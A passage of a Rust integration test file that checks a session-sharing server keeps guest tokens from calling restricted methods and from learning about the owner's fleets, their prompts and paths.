        let r = s.owner.call("share.create", json!({ "read_only": viewer }));
        let mut g = Guest::connect(s.port, r["token"].as_str().unwrap());
        for m in &all {
            let m = m.as_str();
            if OPEN.contains(&m) || (TYPING.contains(&m) && !viewer) {
                continue;
            }
            let e = g.err_code(m, json!({ "target": s.a, "all": true }));
            assert_eq!(e, "unauthorized", "{m}, viewer: {viewer}");
        }
    }
}

/// The fleets, their prompts and their paths are the owner's: a guest hears nothing of them, not
/// even that there are any, though it sees every session.
#[test]
fn guests_hear_nothing_of_a_fleet() {
    let mut s = setup("shfleet");
    let repo = s.srv.home.join("repo");
    std::fs::create_dir(&repo).unwrap();
    let git = |args: &[&str]| {
        let st = std::process::Command::new("git")
            .args(["-c", "user.name=t", "-c", "user.email=t@example.com"])
            .args(args)
            .current_dir(&repo)
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .status()
            .unwrap();
        assert!(st.success(), "git {args:?}");
    };
    git(&["init", "-q"]);
    git(&["commit", "-q", "--allow-empty", "-m", "base"]);
    let mut guests: Vec<Guest> = [true, false]
        .into_iter()
        .map(|viewer| {
            let r = s.owner.call("share.create", json!({ "read_only": viewer }));
            let mut g = Guest::connect(s.port, r["token"].as_str().unwrap());
            g.call(
                "events.subscribe",
                json!({ "kinds": ["fleet.changed", "notify"] }),
            );
            g
        })
        .collect();
    let mut watch = s.srv.client();
    watch.call("events.subscribe", json!({ "kinds": ["fleet.changed"] }));
    s.owner.call(
        "fleet.run",
        json!({ "prompt": "a private task", "cwd": repo.to_str().unwrap(),
                "worktree_root": s.srv.home.join("wt").to_str().unwrap(),
                "attempts": [{ "kind": "sh", "command": ["sh", "-c", "exit 0"] }] }),
    );
    let t = Instant::now();
    loop {
        let l = s.owner.call("fleet.list", json!({}));
        if l["fleets"][0]["state"] == "finished" {
            break;
        }
        assert!(t.elapsed() < Duration::from_secs(20), "{l}");
        std::thread::sleep(Duration::from_millis(50));
    }
    // The owner does hear of it.
    assert!(matches!(watch.read_frame(), Frame::Json(v) if v["event"] == "fleet.changed"));
    // Events come in order: this one is after all of those.
    s.owner.call(
        "notify",
        json!({ "target": s.a, "title": "end", "body": "x" }),
    );
    for g in &mut guests {
        for m in ["fleet.list", "fleet.get", "fleet.diff", "fleet.stop"] {
            assert_eq!(g.err_code(m, json!({})), "unauthorized", "{m}");
        }
        while g.event("notify", 10)["data"]["title"] != "end" {}
        assert!(
            !g.backlog.iter().any(|v| v["event"] == "fleet.changed"),
            "{:?}",
            g.backlog
        );
    }
}
